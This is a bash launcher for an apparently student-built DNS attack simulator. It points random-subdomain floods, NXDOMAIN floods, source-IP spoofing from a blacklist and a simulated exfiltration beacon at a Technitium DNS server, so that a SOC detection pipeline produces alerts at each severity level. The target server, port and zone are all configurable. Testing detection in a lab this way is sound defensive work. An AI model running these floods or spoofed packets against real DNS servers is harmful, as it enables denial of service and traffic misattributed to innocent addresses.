#!/usr/bin/env bash
# Ready-to-run launcher for the Capstone DNS attack simulator.
# Run this from the Linux VM (VMware) that can reach the Technitium DNS server on UDP/53.
#
#   Usage:  ./run-attack.sh <DNS_SERVER_IP> [scenario]
#
#   scenarios:
#     subdomains   random-subdomain flood from top-100000.txt (<label>.cadt.edu.kh)  [default]
#     nxdomain     NXDOMAIN flood         (100k random labels → almost all miss the zone)
#     mixed        random subdomains + random types + random source ports
#     spoof        random subdomains with SPOOFED src IPs from the blacklist (needs sudo)
#     all          every attack mode at once, including src-IP spoofing     (needs sudo)
#     baseline     benign-looking queries against the real zone records
#     severity-demo random subdomains + NXDOMAIN flood → a spread of Low/Medium/High
#
#   Env overrides:
#     PORT=53          target DNS port (default 5353 for local Technitium Docker)
#     DOMAIN=zone      zone to attack (default cadt.edu.kh), e.g. a customer's simulated domain
#     SPOOF=1          append -B $BLACKLIST to ANY scenario (requires root)
#     SUBS=path        override the subdomain wordlist (default: wordlists/top-100000.txt)
#     NX=path          override the NXDOMAIN wordlist (default: wordlists/top-100000.txt)
#     BLACKLIST=path   override the IP blacklist file
#
set -euo pipefail
cd "$(dirname "$0")"
HERE_REPO="$(cd .. && pwd)"   # repo root, for scripts/confirm_impact.py

DNS_SERVER="${1:-}"
SCENARIO="${2:-subdomains}"
PORT="${PORT:-5353}"            # Technitium Docker publishes DNS on host 5353; override: PORT=53 ./run-attack.sh ...
DOMAIN="${DOMAIN:-cadt.edu.kh}" # target zone; a customer's simulated domain works too:
                                #   DOMAIN=mptc.gov.kh ./run-attack.sh 127.0.0.1 subdomains
# Subdomain pool — 100,000 real labels harvested from live DNS data.
# Used both for the random-subdomain flood and (because the pool is far bigger
# than the cadt.edu.kh zone) for the NXDOMAIN flood.
SUBS="${SUBS:-wordlists/top-100000.txt}"
NX="${NX:-wordlists/top-100000.txt}"
BLACKLIST="${BLACKLIST:-wordlists/ip-blacklist/merged-list.txt}"

if [[ -z "$DNS_SERVER" ]]; then
  echo "Usage: $0 <DNS_SERVER_IP> [subdomains|nxdomain|mixed|spoof|all|baseline]"
  echo "  DNS_SERVER_IP = the IP of the machine running Technitium (its DNS)"
  echo "  PORT env var  = DNS port (default 5353 for local Technitium Docker)"
  echo "  SPOOF=1       = add -B <blacklist> to any scenario (needs sudo for raw sockets)"
  echo "  BLACKLIST=... = override the IP blacklist file (default: $BLACKLIST)"
  exit 1
fi

[[ -x ./attack ]] || { echo "[*] building..."; make; }

# Pre-flight: every scenario except baseline needs at least one wordlist.
need_subs=0; need_nx=0
case "$SCENARIO" in
  subdomains|mixed|spoof|all) need_subs=1 ;;
esac
case "$SCENARIO" in
  nxdomain|all) need_nx=1 ;;
esac
(( need_subs )) && [[ ! -r "$SUBS" ]] && {
  echo "[!] subdomain wordlist missing: $SUBS"; exit 1; }
(( need_nx )) && [[ ! -r "$NX" ]] && {
  echo "[!] NXDOMAIN wordlist missing: $NX"; exit 1; }

# Scenarios that spoof source IPs need raw sockets → re-exec under sudo if not root.
needs_root=0
case "$SCENARIO" in
  spoof|all) needs_root=1 ;;
esac
[[ "${SPOOF:-0}" == "1" ]] && needs_root=1

if (( needs_root )) && [[ $EUID -ne 0 ]]; then
  echo "[*] src-IP spoofing needs root → re-executing under sudo..."
  exec sudo -E "$0" "$@"
fi

# Build the common -B flag when SPOOF=1 is set as an override on any scenario.
SPOOF_ARGS=()
if [[ "${SPOOF:-0}" == "1" ]]; then
  [[ -r "$BLACKLIST" ]] || { echo "[!] blacklist not readable: $BLACKLIST"; exit 1; }
  SPOOF_ARGS=(-B "$BLACKLIST")
fi

echo "[*] Target DNS : $DNS_SERVER:$PORT"
echo "[*] Zone       : $DOMAIN"
echo "[*] Scenario   : $SCENARIO"
if (( ${#SPOOF_ARGS[@]} )); then
  echo "[*] Spoof src  : $BLACKLIST"
fi
echo

# make_critical: generate the exfiltration-incident traffic under exfil.$DOMAIN, then record
# the trusted confirmation that raises just that subtree to Critical (docs/SEVERITY_POLICY.md).
# Skipped with NO_CONFIRM=1. Used by the scenarios that aim for a full severity spread.
make_critical() {
  local exfil="exfil.$DOMAIN"
  local target="beacon.c2.data.$exfil"   # one fixed deep name (not a flood), so Critical stays a handful
  echo "    exfiltration beacon to $target → Critical (once confirmed)"
  ./attack "$DNS_SERVER" "$target" -p "$PORT" -t 1 -r 20 -d 4 "${SPOOF_ARGS[@]}" || true
  if [ "${NO_CONFIRM:-0}" != "1" ]; then
    echo "[*] recording the confirmed-impact incident for $exfil (→ Critical)"
    python3 "$HERE_REPO/scripts/confirm_impact.py" add "$exfil" --kind exfiltration \
        --evidence "simulation: beaconing + data egress observed under $exfil" || \
        echo "    (could not record the confirmation; run scripts/confirm_impact.py yourself)"
  fi
}

case "$SCENARIO" in
  subdomains)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 4 -r 500 -d 30 \
        --random-subdomains -w "$SUBS" "${SPOOF_ARGS[@]}" ;;
  nxdomain)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 4 -r 500 -d 30 \
        --nxdomain-flood -W "$NX" "${SPOOF_ARGS[@]}" ;;
  mixed)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 6 -r 1000 -d 60 \
        --random-subdomains -w "$SUBS" --random-types --random-ports \
        "${SPOOF_ARGS[@]}" ;;
  spoof)
    # Random subdomains with each packet carrying a different blacklisted src IP.
    [[ -r "$BLACKLIST" ]] || { echo "[!] blacklist not readable: $BLACKLIST"; exit 1; }
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 8 -r 2000 -d 60 \
        --random-subdomains -w "$SUBS" \
        --random-types \
        -B "$BLACKLIST" ;;
  all)
    # Every traffic attack (random subdomains, random types, NXDOMAIN flood, amplification,
    # cache poisoning, random ports) + spoofed random source IPs → Low/Medium/High, then a
    # confirmed exfiltration incident → Critical. One command, all four severities.
    [[ -r "$BLACKLIST" ]] || { echo "[!] blacklist not readable: $BLACKLIST"; exit 1; }
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 8 -r 2000 -d 60 \
        --all-attacks -w "$SUBS" -W "$NX" -B "$BLACKLIST" || true
    make_critical
    echo "[✓] all done. Allow ~1 min for the SOC pipeline, then refresh the console."
    echo "    Clear the Critical later: scripts/confirm_impact.py clear exfil.$DOMAIN" ;;
  baseline)
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 2 -r 100 -d 30 \
        "${SPOOF_ARGS[@]}" ;;
  severity-demo)
    # Same four severities as "all" but lighter and no root needed (add SPOOF=1 for random
    # source IPs). Low/Medium from random subdomains, High from the NXDOMAIN flood, Critical
    # from the confirmed exfiltration incident (make_critical).
    echo "[*] severity-demo on $DOMAIN"
    echo "    1/3  random subdomains  → Low / Medium"
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 4 -r 500 -d 25 \
        --random-subdomains -w "$SUBS" --random-types "${SPOOF_ARGS[@]}" || true
    echo "    2/3  NXDOMAIN flood     → High"
    ./attack "$DNS_SERVER" "$DOMAIN" -p "$PORT" -t 6 -r 1000 -d 25 \
        --nxdomain-flood -W "$NX" "${SPOOF_ARGS[@]}" || true
    echo "    3/3  make Critical"
    make_critical
    echo "[✓] severity-demo done. Allow ~1 min for the SOC pipeline, then refresh the console."
    echo "    Clear the Critical later: scripts/confirm_impact.py clear exfil.$DOMAIN" ;;
  *)
    echo "unknown scenario: $SCENARIO"; exit 1 ;;
esac
